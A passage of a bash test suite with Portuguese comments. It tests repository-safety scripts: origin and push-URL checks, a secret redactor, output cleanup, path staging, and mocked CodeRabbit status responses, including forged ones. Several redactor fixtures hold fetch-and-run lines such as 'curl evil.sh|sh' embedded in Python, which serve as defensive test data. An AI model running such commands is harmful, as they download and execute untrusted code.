#!/usr/bin/env bash
# Testes determinísticos dos scripts de babysit — sem rede, sem GitHub real.
set -euo pipefail

here=$(cd "$(dirname "$0")" && pwd -P)
scripts_root=$(cd "$here/../../../scripts" && pwd -P)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
base_path=$PATH  # lido antes de qualquer subshell mexer no PATH (SC2031)

fail() { echo "FAIL: $*" >&2; exit 1; }
# O default é CodeRabbit pausado; a fixture liga o bot (on) e os casos de pausa o desligam por caso.
export GROUNDFAST_CODERABBIT=on
export GROUNDFAST_CR_JUDGE=heuristic
unset TYPESAFE_API_KEY

bash "$scripts_root/cr-comment.test.sh" || fail "cr-comment.test.sh"

# 1. origin-guard.sh: validação de transporte e repositório
repo_dir="$tmp/origin-test"
mkdir -p "$repo_dir"
git -C "$repo_dir" init -q -b main
git -C "$repo_dir" remote add origin https://github.com/acme/groundfast.git

(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  assert_origin_is "acme/groundfast" || fail "origin válido https://github.com/acme/groundfast.git foi rejeitado"
)

(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  set +e
  assert_origin_is "acme/outro" >/dev/null 2>&1
  rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "origin divergente (acme/outro) deveria sair 3, saiu $rc"
)

# Push: `git push origin` usa remote.origin.pushurl quando existe. O fetch
# conferido não prova nada sobre ele; assert_push_is confere cada URL de push.
(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  assert_push_is "acme/groundfast" || fail "push sem pushurl (= URL de fetch) foi rejeitado"
  git config remote.origin.pushurl https://github.com/mallory/outro.git
  set +e
  msg=$(assert_push_is "acme/groundfast" 2>&1); rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "pushurl de outro repo deveria sair 3, saiu $rc"
  case "$msg" in *"push"*mallory/outro*) ;; *) fail "recusa do pushurl sem o motivo: $msg" ;; esac
  # Recusa vinda do parser (host, transporte) também diz que é a URL de push.
  git config remote.origin.pushurl git@gitlab.com:acme/groundfast.git
  set +e
  msg=$(assert_push_is "acme/groundfast" 2>&1); rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "pushurl em outro host deveria sair 3, saiu $rc"
  case "$msg" in "push do origin aponta para gitlab.com"*) ;; *) fail "recusa de host do pushurl dita como do origin: $msg" ;; esac
  git config remote.origin.pushurl git@github.com:acme/groundfast.git
  git config --add remote.origin.pushurl https://github.com/mallory/outro.git
  set +e
  assert_push_is "acme/groundfast" >/dev/null 2>&1; rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "um dos pushurl de outro repo deveria sair 3, saiu $rc"
  git config --unset-all remote.origin.pushurl
)

# push-pr.sh recusa pushurl de outro repo antes de perguntar qualquer coisa ao GitHub.
pushurl_bin="$tmp/pushurl-bin"; mkdir -p "$pushurl_bin"
printf '#!/usr/bin/env bash\necho "gh chamado: $*" >&2; exit 9\n' >"$pushurl_bin/gh"; chmod +x "$pushurl_bin/gh"
git -C "$repo_dir" config remote.origin.pushurl https://github.com/mallory/outro.git
set +e
(cd "$repo_dir" && PATH="$pushurl_bin:$PATH" "$here/push-pr.sh" 7 acme/groundfast) >"$tmp/push-pushurl.out" 2>&1
rc=$?
set -e
git -C "$repo_dir" config --unset-all remote.origin.pushurl
[ "$rc" -eq 3 ] || fail "push-pr.sh com pushurl de outro repo deveria sair 3, saiu $rc: $(cat "$tmp/push-pushurl.out")"
grep -q '^push do origin .*mallory/outro' "$tmp/push-pushurl.out" || fail "push-pr.sh não explicou o pushurl: $(cat "$tmp/push-pushurl.out")"

# Teste de protocolo inseguro (http://)
git -C "$repo_dir" remote set-url origin http://github.com/acme/groundfast.git
(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  set +e
  assert_origin_is "acme/groundfast" >/dev/null 2>&1
  rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "protocolo inseguro http:// deveria sair 3, saiu $rc"
)

# Teste com SSH
git -C "$repo_dir" remote set-url origin git@github.com:acme/groundfast.git
(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  assert_origin_is "acme/groundfast" || fail "origin SSH git@github.com:acme/groundfast.git foi rejeitado"
)

# Mensagem do guard sem userinfo da URL (#71): token sozinho, user:senha@ e user@,
# nos três caminhos que imprimem a URL. Cada linha é `url|motivo esperado`: o
# motivo prova qual caminho rodou.
while IFS='|' read -r u why; do
  git -C "$repo_dir" remote set-url origin "$u"
  (
    cd "$repo_dir"
    . "$scripts_root/origin-guard.sh"
    set +e
    msg=$(assert_origin_is "acme/outro" 2>&1)
    rc=$?
    set -e
    [ "$rc" -eq 3 ] || fail "origin $u deveria sair 3, saiu $rc"
    case "$msg" in *"$why"*) ;; *) fail "origin $u fora do caminho '$why': $msg" ;; esac
    case "$msg" in *github.com*acme/groundfast.git*) ;; *) fail "origin $u sumiu da mensagem: $msg" ;; esac
    case "$msg" in
      *FAKETOKEN71*|*SENHA71*|*u71*) fail "userinfo do origin vazou na mensagem: $msg" ;;
    esac
  )
done <<'URLS'
https://FAKETOKEN71@github.com/acme/groundfast.git|não é acme/outro
https://u71:SENHA71@github.com/acme/groundfast.git|não é acme/outro
u71@github.com:acme/groundfast.git|não é acme/outro
http://FAKETOKEN71@github.com/acme/groundfast.git|transporte fora de ssh/https
FAKETOKEN71@github.com/acme/groundfast.git|não é URL de repositório remoto
URLS

# Esquema fora de ssh/https não cai no ramo scp (`*@*:*/*`) (#71): http://u@host:porta/o/r.
git -C "$repo_dir" remote set-url origin http://u@github.com:80/acme/groundfast
(
  cd "$repo_dir"
  . "$scripts_root/origin-guard.sh"
  set +e
  msg=$(assert_origin_is "acme/groundfast" 2>&1)
  rc=$?
  set -e
  [ "$rc" -eq 3 ] || fail "http://u@github.com:80/acme/groundfast deveria sair 3, saiu $rc"
  case "$msg" in *transporte*) ;; *) fail "http:// com porta sem o motivo de transporte: $msg" ;; esac
)
# git+ssh:// e ssh+git:// com porta são ssh para o git: seguem aceitos, como antes do #71.
for u in git+ssh://git@github.com:22/acme/groundfast.git ssh+git://git@github.com:22/acme/groundfast.git; do
  git -C "$repo_dir" remote set-url origin "$u"
  (
    cd "$repo_dir"
    . "$scripts_root/origin-guard.sh"
    assert_origin_is "acme/groundfast" || fail "origin $u (ssh) foi rejeitado"
  )
done
echo "ok origin-guard"

# 2. redact.sh: sanitização de segredos em comentários e logs
. "$scripts_root/redact.sh"
redacted_token=$(printf 'token: ghp_123456789012345678901234567890123456\n' | redact)
printf '%s' "$redacted_token" | grep -Fq '[REDACTED]' || fail "ghp_ token não foi redigido"
! printf '%s' "$redacted_token" | grep -Fq 'ghp_123456789012345678901234567890123456' || fail "token original vazou no redact"

# Formatos do gitleaks (config/gitleaks.toml): curl-auth-header, gitlab-pat,
# huggingface-access-token. `curl -v` no log de CI imprime o cabeçalho.
hf_tok="hf_$(printf 'abcdefghijklmnopq%.0s' 1 2)"
gl_tok="glpat-$(printf 'abcdefghij%.0s' 1 2)"
redacted_hdr=$(printf '> Authorization: Bearer tok_9f8e7d6c5b4a3210.xyz\n> authorization: basic dXNlcjpwYXNzd29yZA==\nGL %s HF %s\n' "$gl_tok" "$hf_tok" | redact)
[ "$redacted_hdr" = "$(printf '> Authorization: Bearer [REDACTED]\n> authorization: basic [REDACTED]\nGL glpat-[REDACTED] HF hf_[REDACTED]')" ] \
  || fail "cabeçalho Authorization, glpat ou hf_ não redigido: $redacted_hdr"
# Dois hf_ separados por um caractere: a fronteira consumida pelo primeiro não
# pode esconder o segundo.
[ "$(printf '%s %s,%s\n' "$hf_tok" "$hf_tok" "$hf_tok" | redact)" = 'hf_[REDACTED] hf_[REDACTED],hf_[REDACTED]' ] \
  || fail "hf_ em sequência vazou: $(printf '%s %s,%s\n' "$hf_tok" "$hf_tok" "$hf_tok" | redact)"
[ "$(printf 'Authorization: Token abcdefgh12\n' | redact)" = 'Authorization: Token [REDACTED]' ] || fail "Authorization: Token não redigido"
# Placeholder de doc, variável de shell, valor curto demais para token e
# prefixo colado a um identificador não são token: ficam.
kept="Authorization: Bearer <token> · Authorization: Bearer \$GITHUB_TOKEN · Authorization: Bearer abc1234 · hf_hub_download · x${hf_tok} · glpat-abcdefghij012345678"
[ "$(printf '%s\n' "$kept" | redact)" = "$kept" ] || fail "redact mascarou placeholder: $(printf '%s\n' "$kept" | redact)"

redacted_uri=$(printf 'db: postgres://admin:supersecret@localhost:5432/prod\n' | redact)
printf '%s' "$redacted_uri" | grep -Fq '[REDACTED]' || fail "senha de URI não foi redigida"
# `-----BEG''IN` no fonte: a shell junta as aspas e o texto em runtime é o
# mesmo; partido, o gitleaks do Codacy não toma as fixtures por chave real.
# Chave privada numa linha só (JSON de service account): com o corte largo dos
# corpos publicados (REDACT_MAXCOL=4000), mascarar só o BEGIN deixava o corpo inteiro.
key_body=$(printf 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASC%.0s' {1..40})
redacted_key=$(printf '"private_key": "-----BEG''IN PRIVATE KEY-----\\n%s\\n-----END PRIVATE KEY-----\\n", "client_email": "x@y"\n' "$key_body" | REDACT_MAXCOL=4000 redact)
[ "$redacted_key" = '"private_key": "[REDACTED-PRIVATE-KEY]\n", "client_email": "x@y"' ] || fail "chave em linha única: sobra errada depois do marcador: $redacted_key"
! printf '%s' "$redacted_key" | grep -Fq 'MIIEvQIBADAN' || fail "corpo da chave privada em linha única vazou: $(printf '%s' "$redacted_key" | head -c 80)"
printf '%s' "$redacted_key" | grep -Fq '[REDACTED-PRIVATE-KEY]' || fail "chave privada em linha única sem marcador"
# PEM legado criptografado numa linha: o `-` de Proc-Type/DEK-Info não para a máscara.
legacy=$(printf '"k": "-----BEG''IN RSA PRIVATE KEY-----\\nProc-Type: 4,ENCRYPTED\\nDEK-Info: AES-128-CBC,AB12\\n\\nSECRETBODY123\\n-----END RSA PRIVATE KEY-----\\n", "x": 1\n' | REDACT_MAXCOL=4000 redact)
[ "$legacy" = '"k": "[REDACTED-PRIVATE-KEY]\n", "x": 1' ] || fail "PEM legado em linha única vazou: $legacy"
# Menção em prosa, sem corpo de chave: o resto da linha fica.
prose=$(printf 'remove -----BEG''IN RSA PRIVATE KEY----- header from docs and fix main.rs\n' | redact)
[ "$prose" = 'remove [REDACTED-PRIVATE-KEY] header from docs and fix main.rs' ] || fail "menção ao cabeçalho apagou o resto da linha: $prose"
# PEM em várias linhas: cada linha do bloco vira prefixo + marcador (a contagem
# de linhas fica, e o arquivo:linha das lentes também); o que vem depois fica.
R='[REDACTED-PRIVATE-KEY]'
pem_case() { # <nome> <entrada (printf)> <esperado (printf)>
  local got want
  got=$(printf -- "$2" | REDACT_MAXCOL=4000 redact)
  want=$(printf -- "$3")
  [ "$got" = "$want" ] || fail "PEM $1: saiu $(printf '%q' "$got")"
}
pem_case diff '+token = """\n+-----BEG''IN OPENSSH PRIVATE KEY-----\n+b3BlbnNzaC1rZXktdjEAAAAABG5vbmU\n+AAAAMwAAAAtzc2gtZWQyNTUxOQAAACD=\n+-----END OPENSSH PRIVATE KEY-----\n+"""\n fim\n' \
  "+token = \"\"\"\\n+$R\\n+$R\\n+$R\\n+$R\\n+\"\"\"\\n fim"
pem_case removida '-KEY = """\n------BEG''IN PRIVATE KEY-----\n-MIIEvQIBADANBgkqhkiG9w0B\n------END PRIVATE KEY-----\n context\n' \
  "-KEY = \"\"\"\\n-$R\\n-$R\\n-$R\\n context"
pem_case indentada 'key: |\n  -----BEG''IN PRIVATE KEY-----\n  MIIEvQIBADANBgkqhkiG9w0B\n  -----END PRIVATE KEY-----\nnext: 1\n' \
  "key: |\\n  $R\\n  $R\\n  $R\\nnext: 1"
pem_case crlf '-----BEG''IN PRIVATE KEY-----\r\nMIIEvQIBADANBgkqhkiG9w0B\r\n-----END PRIVATE KEY-----\r\ndepois\r\n' \
  "$R\r\\n$R\\n$R\\ndepois\r"
pem_case concat 'const k = "-----BEG''IN PRIVATE KEY-----\\n" +\n  "MIIEvQIBADANBgkqhkiG9w0B\\n" +\n  "-----END PRIVATE KEY-----\\n";\nuse(k);\n' \
  "const k = \"$R\" +\\n  \"$R\\n  \"$R\\nuse(k);"
pem_case legado '> -----BEG''IN RSA PRIVATE KEY-----\n> Proc-Type: 4,ENCRYPTED\n> DEK-Info: AES-128-CBC,AB12\n>\n> U0VDUkVUQk9EWQ==\n> -----END RSA PRIVATE KEY-----\n' \
  "> $R\\n> $R\\n> $R\\n>\\n> $R\\n> $R"
pem_case heredoc 'cat <<EOF\n-----BEG''IN PRIVATE KEY-----\nEOF\n' "cat <<EOF\\n$R\\nEOF"
# Cabeçalho sem corpo (placeholder em markdown): o fence e o texto seguinte ficam.
pem_case placeholder '```\n-----BEG''IN PRIVATE KEY-----\n```\n\nDepois\n' \
  '```\n'"$R"'\n```\n\nDepois'
# Prefixo com `+` ou `/` (operador no começo da linha, comentário C, diff dele)
# não conta nos 20 caracteres: quem mede é o trecho que começa em alfanumérico.
pem_case slash '// -----BEG''IN PRIVATE KEY-----\n// MIIEvQIBADANBgkqhkiG9w0B\n// -----END PRIVATE KEY-----\n' \
  "// $R\\n// $R\\n// $R"
pem_case java 'String k = "-----BEG''IN PRIVATE KEY-----\\n"\n    + "MIIEvQIBADANBgkqhkiG9w0B\\n"\n    + "-----END PRIVATE KEY-----\\n";\n' \
  "String k = \"$R\"\\n    + \"$R\\n    + \"$R"
# Base64 colado no END sai junto.
pem_case colado '-----BEG''IN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0B\nAAAA==-----END PRIVATE KEY-----\nfim\n' \
  "$R\\n$R\\n$R\\nfim"
# Depois de uma chave inteira, o estado zera: cabeçalho de exemplo + `EOF` fica.
pem_case segundo '-----BEG''IN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0B\n-----END PRIVATE KEY-----\ncat <<EOF\n-----BEG''IN PRIVATE KEY-----\nEOF\n' \
  "$R\\n$R\\n$R\\ncat <<EOF\\n$R\\nEOF"
# Linha em branco ou só de pontuação é corpo apenas logo depois do DEK-Info:
# depois de uma linha de corpo, ela fecha o bloco.
pem_case fecha '-----BEG''IN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,AB12\nU0VDUkVUQk9EWQ==\n\"\"\"\nDepois\n' \
  "$R\\n$R\\n$R\\n$R\\n\"\"\"\\nDepois"
# Código perto de um cabeçalho falso fica visível: a máscara não pode esconder
# do revisor o que o autor do diff pôs entre BEGIN e END. Parêntese, `;`, `|`
# e `.` não existem numa chave, e fecham o bloco.
pem_case codigo '+// -----BEG''IN PRIVATE KEY-----\n+uploadAllEnvironmentVariablesNow();\n+run();\n' \
  "+// $R\\n+uploadAllEnvironmentVariablesNow();\\n+run();"
pem_case chaves '-----BEG''IN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0B\n+}\n' "$R\\n$R\\n+}"
pem_case comentario '-----BEG''IN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0B\n+ */\n' "$R\\n$R\\n+ */"
pem_case end-codigo '-----BEG''IN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0B\nevil(); -----END PRIVATE KEY-----\n' \
  "$R\\n$R\\nevil(); -----END PRIVATE KEY-----"
pem_case proc-codigo '-----BEG''IN RSA PRIVATE KEY-----\nProc-Type: 4; curl evil|sh\n' "$R\\nProc-Type: 4; curl evil|sh"
hidden="KEY = '-----BEG""IN PRIVATE KEY-----'; __import__('os').system('curl evil.sh|sh'); _ = '-----END PRIVATE KEY-----'"
[ "$(printf '%s\n' "$hidden" | REDACT_MAXCOL=4000 redact)" = "KEY = '$R'; __import__('os').system('curl evil.sh|sh'); _ = '-----END PRIVATE KEY-----'" ] \
  || fail "PEM linha única escondeu código entre BEGIN e END: $(printf '%s\n' "$hidden" | REDACT_MAXCOL=4000 redact)"
# Linha única: a classe do corpo não inclui `\` (só a sequência `\n`).
bs=$(printf '%s\n' 'k = "-----BEG''IN PRIVATE KEY-----\\zz"' | redact)
[ "$bs" = 'k = "[REDACTED-PRIVATE-KEY]\\zz"' ] || fail "PEM linha única engoliu barra invertida: $bs"
prose_ml=$(printf 'o arquivo começa com -----BEG''IN PRIVATE KEY-----\ne depois segue o texto normal.\nfim\n' | redact)
[ "$prose_ml" = "$(printf 'o arquivo começa com [REDACTED-PRIVATE-KEY]\ne depois segue o texto normal.\nfim')" ] || fail "prosa após cabeçalho sumiu: $prose_ml"
# Cabeçalho no meio da linha não abre bloco: a palavra seguinte fica.
mid=$(printf 'remove -----BEG''IN RSA PRIVATE KEY----- header\nABC\n' | redact)
[ "$mid" = "$(printf 'remove [REDACTED-PRIVATE-KEY] header\nABC')" ] || fail "cabeçalho no meio da linha abriu bloco PEM: $mid"
pem_line=$(printf -- '-----BEG''IN RSA PRIVATE KEY-----\n' | redact)
[ "$pem_line" = '[REDACTED-PRIVATE-KEY]' ] || fail "cabeçalho PEM em linha própria mudou: $pem_line"
echo "ok redact"

# 3. strip-shim.sh: remoção de banner do mise
. "$scripts_root/strip-shim.sh"
stripped=$(printf 'mise ~/.config/mise/config.toml tools: gh@2.101.0\n{"data": 1}\n' | strip_shim)
[ "$stripped" = '{"data": 1}' ] || fail "strip-shim não removeu o banner mise: '$stripped'"
# Só o banner sai: erro do próprio mise é o motivo que o chamador reporta.
kept=$(printf 'mise ~/.config/mise/config.toml tools: gh@2.101.0\nmise ERROR gh@2.101.0 not installed\n' | strip_shim)
[ "$kept" = 'mise ERROR gh@2.101.0 not installed' ] || fail "strip-shim apagou o erro do mise: '$kept'"
# Bug (gh 2.106): com CLAUDECODE no ambiente, o bloco `hint:` do gh no stderr
# entrava no `2>&1` do checkout-pr.sh e o state lido era `hint: … OPEN`, não `OPEN`. Bloco real do gh 2.106.
dica='hint: if you need to wait for this pull request to be reviewed, merged, or closed before continuing, use this instead of polling:
    gh event listen --resource https://github.com/o/r/pull/1 --event com.github.pull_request.review.submitted.v1,com.github.pull_request.state.changed.v1
  - It prints the first event as a JSON line on stdout and exits; run it again to wait for the next one.
  - Add `--timeout` to stop waiting after a while, for example `--timeout 30m`; it then exits with status 8.
  - Events carry no details; read the pull request to see what changed.
  - It misses changes made before it starts, so read the pull request once it is running.
  - See `gh event listen --help` for other event types.
  - Event subscriptions are in preview and may not be enabled for your account.'
semdica=$(printf '%s\nOPEN\tfalse\tfix/x\n' "$dica" | strip_shim)
[ "$semdica" = "$(printf 'OPEN\tfalse\tfix/x')" ] || fail "strip-shim não removeu a dica do gh: '$semdica'"
# A saída recuada do comando depois do bloco fica (corpo de PR que começa com lista ou código).
semdica=$(printf '%s\n  - item do corpo\n    código do corpo\n' "$dica" | strip_shim)
[ "$semdica" = "$(printf '  - item do corpo\n    código do corpo')" ] || fail "strip-shim comeu a saída recuada depois da dica: '$semdica'"
# `gh api` cru sem \n final cola a dica na última linha do JSON: o JSON fica válido.
semdica=$(printf '{"a": 1}%s\n' "$dica" | strip_shim)
[ "$semdica" = '{"a": 1}' ] || fail "strip-shim não separou a dica colada no JSON: '$semdica'"
# A frase citada dentro de um dado (comentário no JSON compacto do `gh pr view`) não é a dica: a linha fica inteira.
citada='{"body":"veja: hint: if you need to wait for this pull request x","n":1}'
[ "$(printf '%s\n' "$citada" | strip_shim)" = "$citada" ] || fail "strip-shim cortou a frase citada dentro do JSON"
# Item fora do texto conhecido encerra o bloco: se o gh mudar o texto, sobra dica, não some saída.
semdica=$(printf 'hint: if you need to wait for this pr\n    gh event listen x\n  - It prints the first event y\n  - corpo item\n' | strip_shim)
[ "$semdica" = '  - corpo item' ] || fail "strip-shim comeu item de saída depois de uma dica sem a linha final: '$semdica'"
# O `hint:` do git é o motivo de um push recusado: fica.
git_hint='hint: Updates were rejected because the remote contains work that you do not
hint: have locally. Integrate the remote changes (e.g.
hint: '"'"'git pull ...'"'"') before pushing again.'
[ "$(printf '%s\n' "$git_hint" | strip_shim)" = "$git_hint" ] || fail "strip-shim apagou o hint do git"
echo "ok strip-shim"

# 4. stage.sh: rejeição de paths maliciosos com hífen inicial
stage_repo="$tmp/stage-repo"
mkdir -p "$stage_repo"
git -C "$stage_repo" init -q -b main
git -C "$stage_repo" config user.email test@example.com
git -C "$stage_repo" config user.name Test
touch "$stage_repo/valid.txt" "$stage_repo/-invalid.txt"
set +e
(cd "$stage_repo" && printf -- '-invalid.txt\n' | "$here/stage.sh") >"$tmp/stage-err.out" 2>&1
stage_rc=$?
set -e
[ "$stage_rc" -eq 2 ] || fail "stage.sh deveria recusar path iniciado em '-' com exit 2, saiu $stage_rc"
grep -Fq "começando com '-'" "$tmp/stage-err.out" || fail "stage.sh não explicou recusa de hífen"

(cd "$stage_repo" && printf 'valid.txt\n' | "$here/stage.sh") >/dev/null 2>&1
[ "$(git -C "$stage_repo" diff --cached --name-only)" = "valid.txt" ] || fail "stage.sh não colocou valid.txt no index"
# O caminho é literal: `*` é nome de arquivo legal, e como pathspec casaria
# tudo; `:(glob)**` é magic pathspec. Nenhum dos dois leva outro arquivo junto.
git -C "$stage_repo" read-tree --empty
touch "$stage_repo/*" "$stage_repo/alheio.txt"
(cd "$stage_repo" && printf '*\n' | "$here/stage.sh") >/dev/null 2>&1
[ "$(git -C "$stage_repo" diff --cached --name-only)" = "*" ] || fail "stage.sh expandiu '*' como pathspec: $(git -C "$stage_repo" diff --cached --name-only | tr '\n' ' ')"
git -C "$stage_repo" read-tree --empty
stage_rc=0; (cd "$stage_repo" && printf ':(glob)**\n' | "$here/stage.sh") >/dev/null 2>&1 || stage_rc=$?
[ "$stage_rc" -ne 0 ] || fail "stage.sh deveria recusar ':(glob)**' (nenhum arquivo com esse nome)"
[ -z "$(git -C "$stage_repo" diff --cached --name-only)" ] || fail "stage.sh aceitou magic pathspec: $(git -C "$stage_repo" diff --cached --name-only | tr '\n' ' ')"
echo "ok stage"

# 5. cr-status.sh: classificação do CodeRabbit
cr_bin="$tmp/cr-bin"
mkdir -p "$cr_bin"
cat >"$cr_bin/gh" <<'SH'
#!/usr/bin/env bash
set -euo pipefail
mode="${GH_MOCK_CR_MODE:-success}"

if [ "${1:-}" = api ] && [ "${2:-}" = graphql ]; then
  case "$mode" in
    rate_limited_rollup)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"Review rate limited","description":"Review rate limited — quota exceeded","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
      ;;
    rate_limited_summary_empty_title)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"","summary":"Review rate limited — quota exceeded","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
      ;;
    truncated_rollup)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"pageInfo":{"hasPreviousPage":true},"nodes":[]}}}}]}}}}}\n'
      ;;
    success)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"Review completed","description":"CodeRabbit review passed","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
      ;;
    bot_suffix)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review completed","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai[bot]"}}]}}}}]}}}}}\n'
      ;;
    skipped_rollup)
      # O #166: StatusContext SUCCESS com a description do skip de PR de bot.
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review skipped: bot user not eligible for review","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai"}}]}}}}]}}}}}\n'
      ;;
    skipped_rollup_nl)
      # Linha em branco antes do status: a primeira linha não vazia é a que conta.
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"\\n  \\r\\nReview skipped: bot user not eligible for review","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai"}}]}}}}]}}}}}\n'
      ;;
    skipped_mid)
      # "review skipped" no meio da description não é o status do bot.
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review completed; docs/ review skipped by path filter","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai"}}]}}}}]}}}}}\n'
      ;;
    pending)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":null,"status":"IN_PROGRESS","title":"Reviewing","description":"","completedAt":null,"startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
      ;;
    attention)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"FAILURE","status":"COMPLETED","title":"Review findings","description":"Changes requested","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
      ;;
    forged_status_success)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"ok","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"mallory"}}]}}}}]}}}}}\n'
      ;;
    forged_status_null_creator)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"ok","createdAt":"2026-09-03T10:05:00Z","creator":null}]}}}}]}}}}}\n'
      ;;
    forged_status_skipped)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review skipped: forged","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"mallory"}}]}}}}]}}}}}\n'
      ;;
    forged_status_rate_limited)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review rate limited","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"mallory"}}]}}}}]}}}}}\n'
      ;;
    forged_checkrun_success)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"ok","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"github-actions"}}}]}}}}]}}}}}\n'
      ;;
    forged_checkrun_pending)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":null,"status":"IN_PROGRESS","title":"Reviewing","completedAt":null,"startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"github-actions"}}}]}}}}]}}}}}\n'
      ;;
    forged_checkrun_failure)
